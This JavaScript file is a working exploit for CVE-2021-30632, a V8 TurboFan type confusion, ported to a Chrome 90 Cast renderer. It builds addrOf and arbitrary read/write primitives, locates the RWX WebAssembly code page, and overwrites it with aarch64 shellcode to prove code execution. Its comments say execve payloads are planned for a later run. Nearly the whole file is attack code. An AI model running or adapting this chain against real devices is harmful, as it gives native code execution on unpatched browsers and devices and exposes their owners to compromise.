// t30632.js — CVE-2021-30632: TurboFan global-property type confusion.
//
// Fixed in Chrome 93.0.4577.82; this device runs Chrome 90.0.4430.225
// (V8 9.0.257.39, confirmed from the OSS tarball) => the bug is PRESENT.
// Port of github/securitylab's poc.js (tested on v8 9.3 x64) to the Cast
// renderer: report() instead of console.log, aarch64 shellcode instead of
// x86-64, staged reports so partial results survive a renderer death.
//
// Probe order (smallest shellcode first — a crash loses later reports):
//   A. wasm sanity: main() === 42 with the stock body.
//   B. the confusion sequence -> addrs (raw halves, hex).
//   C. addrOf(instance) -> instanceAddr; arbRead scan of instanceAddr+0x10..0x78
//      to locate the RWX code pointer (PoC uses +0x60 on 9.3; 9.0 may differ).
//   D. overwrite the wasm body with aarch64 shellcode and call it:
//      marker  (mov w0,#0xBEEF; ret)          -> main() === 0xBEEF proves RCE
//      getuid  (mov w8,#174; svc #0; ret)     -> main() === uid of renderer
//      (openat/execve follow in run 2 once offsets + body slack are known.)
// SCRIPT-GLOBAL x: V8 gives script-level declarations a PropertyCell
// (kConstantType). The 30632 confusion lives in global-property stores, so x
// MUST be global — a function-local `var x` is a context slot with no
// PropertyCell and the confusion never fires (observed: oobRead -> [4,4]).
var x;
(function () {
  function rep(k, v) { try { report('test:t30632:' + k, v); } catch (e) {} }
  function hex(n) { try { return Number(n).toString(16); } catch (e) { return String(n); } }

  // ---- A. wasm module: (module (func (export "main") (result i32)
  //      (i32.const 42))). Same bytes as the PoC. --------------------------
  var code = new Uint8Array([
    0, 97, 115, 109, 1, 0, 0, 0,
    1, 133, 128, 128, 128, 0, 1, 96, 0, 1, 127,
    3, 130, 128, 128, 128, 0, 1, 0,
    4, 132, 128, 128, 128, 0, 1, 112, 0, 0,
    5, 131, 128, 128, 128, 0, 1, 0, 1,
    6, 129, 128, 128, 128, 0, 0,
    7, 145, 128, 128, 128, 0, 2, 6, 109, 101, 109, 111, 114, 121, 2, 0,
    4, 109, 97, 105, 110, 0, 0,
    10, 138, 128, 128, 128, 0, 1, 132, 128, 128, 128, 0, 0, 65, 42, 11
  ]);
  var module, instance, main;
  try {
    module = new WebAssembly.Module(code);
    instance = new WebAssembly.Instance(module);
    main = instance.exports.main;
    rep('A_wasm', { mainReturns: main() });          // expect 42
  } catch (e) {
    rep('A_wasm', { error: String(e) });
    return;
  }

  // ---- B. the confusion sequence (PoC verbatim) ---------------------------
  function foo(y) { x = y; }
  function oobRead() { return [x[20], x[24]]; }
  function oobWrite(addr) { x[24] = addr; }

  var arr0 = new Array(10); arr0.fill(1); arr0.a = 1;
  var arr1 = new Array(10); arr1.fill(2); arr1.a = 1;
  var arr2 = new Array(10); arr2.fill(3); arr2.a = 1;
  x = arr0;
  var arr = new Array(30); arr.fill(4); arr.a = 1;
  var b = new Array(1); b.fill(1);
  var writeArr = [1.1];

  for (var i = 0; i < 19321; i++) {
    if (i == 19319) arr2[0] = 1.1;
    foo(arr1);
  }
  x[0] = 1.1;                              // arr0 elements SMI -> DOUBLE
  for (i = 0; i < 20000; i++) oobRead();
  for (i = 0; i < 20000; i++) oobWrite(1.1);
  foo(arr);                                // x = arr under the stale assumption

  var view = new ArrayBuffer(24);
  var dblArr = new Float64Array(view);
  var intView = new Int32Array(view);
  var bigIntView = new BigInt64Array(view);
  b[0] = instance;
  var addrs = oobRead();
  // DIAGNOSTIC: raw values so we can see whether the confusion fired.
  // A fired confusion yields pointer-like doubles (ftoi(addrs) large);
  // a dead one yields the groom value (4) -> ftoi = 0x4010000000000000.
  rep('B_addrs', {
    a0: hex(dblArr[0] = addrs[0], intView[0], intView[1]),
    raw: [hex(addrs[0]), hex(addrs[1])],
    rawBits: [hex(ftoi(addrs[0])), hex(ftoi(addrs[1]))],
    asNum: [addrs[0], addrs[1]],
    fired: ftoi(addrs[0]) > 0x100000000   // pointer-like?
  });

  // DIAGNOSTIC 2: does a LONGER warm-up fire the confusion on 9.0?
  // Fresh closures + fresh arrays, 60000 warmup iterations instead of 19321.
  (function () {
    var arr0b = new Array(10); arr0b.fill(1); arr0b.a = 1;
    var arr1b = new Array(10); arr1b.fill(2); arr1b.a = 1;
    x = arr0b;
    function foob(y) { x = y; }
    function oobReadb() { return [x[20], x[24]]; }
    var arrb = new Array(30); arrb.fill(4); arrb.a = 1;
    var bb = new Array(1); bb.fill(1);
    for (var i = 0; i < 60000; i++) foob(arr1b);
    x[0] = 1.1;
    for (i = 0; i < 20000; i++) oobReadb();
    foob(arrb);
    bb[0] = instance;
    var a2 = oobReadb();
    rep('B2_warm60000', {
      fired: ftoi(a2[0]) > 0x100000000,
      rawBits: [hex(ftoi(a2[0])), hex(ftoi(a2[1]))]
    });
    x = arr;   // restore the main confused state so C/D still work
  })();

  function ftoi32(f) { dblArr[0] = f; return [intView[0], intView[1]]; }
  function i32tof(i1, i2) { intView[0] = i1; intView[1] = i2; return dblArr[0]; }
  function itof(i) { bigIntView = BigInt(i); return dblArr[0]; }
  function ftoi(f) { dblArr[0] = f; return bigIntView[0]; }

  dblArr[0] = addrs[0];
  dblArr[1] = addrs[1];

  function addrOf(obj) { b[0] = obj; var a = oobRead(); dblArr[0] = a[0]; return intView[1]; }
  function arbRead(addr) {
    var e = ftoi32(addrs[1]);
    oobWrite(i32tof(addr, e[1]));
    return writeArr[0];
  }

  // ---- C. instance address + RWX pointer scan -----------------------------
  var instanceAddr = addrOf(instance);
  rep('C_instance', { instanceAddr: hex(instanceAddr) });

  var rwxAddr = null;
  try {
    var scan = {};
    for (var off = 0x10; off <= 0x78; off += 8) {
      var v = arbRead(instanceAddr + off);
      scan['+0x' + off.toString(16)] = hex(ftoi(v));
      // The PoC's +0x60 (v8 9.3) is the jump-table/native-code pointer.
      if (off == 0x60) rwxAddr = ftoi(v);
    }
    rep('C_rwx_scan', scan);
  } catch (e) { rep('C_rwx_scan', { error: String(e) }); }

  // ---- D. shellcode probes (aarch64) --------------------------------------
  function writeBody(bytes) {
    // Overwrite the compiled body of `main` in the RWX region.
    if (rwxAddr === null) { rep('D', { error: 'no rwxAddr' }); return false; }
    var intArr = new Uint8Array(400);
    var intArrAddr = addrOf(intArr);
    var backing = ftoi(arbRead(intArrAddr + 0x20));
    var e = ftoi32(addrs[1]);
    oobWrite(i32tof(intArrAddr + 0x20, e[1]));
    writeArr[0] = rwxAddr;                  // PoC verbatim
    for (var k = 0; k < bytes.length; k++) intArr[k] = bytes[k];
    rep('D_write', { intArrAddr: hex(intArrAddr), backing: hex(backing),
                     wrote: bytes.length });
    return true;
  }

  // marker: mov w0, #0xBEEF; ret
  var marker = [0xE0, 0xDD, 0x97, 0x52, 0xC0, 0x03, 0x5F, 0xD6];
  // getuid: mov w8, #174; svc #0; ret   (174<<5 = 0x15C0 -> 0x528015C8)
  var getuid = [0xC8, 0x15, 0x80, 0x52, 0x01, 0x00, 0x00, 0xD4, 0xC0, 0x03, 0x5F, 0xD6];

  if (writeBody(marker)) {
    try { rep('D_marker', { mainReturns: main(), expect: 0xBEEF,
                            ok: main() === 0xBEEF }); } catch (e) {
      rep('D_marker', { error: String(e) }); }
  }
  if (writeBody(getuid)) {
    try { rep('D_getuid', { mainReturns: main() }); } catch (e) {
      rep('D_getuid', { error: String(e) }); }
  }
})();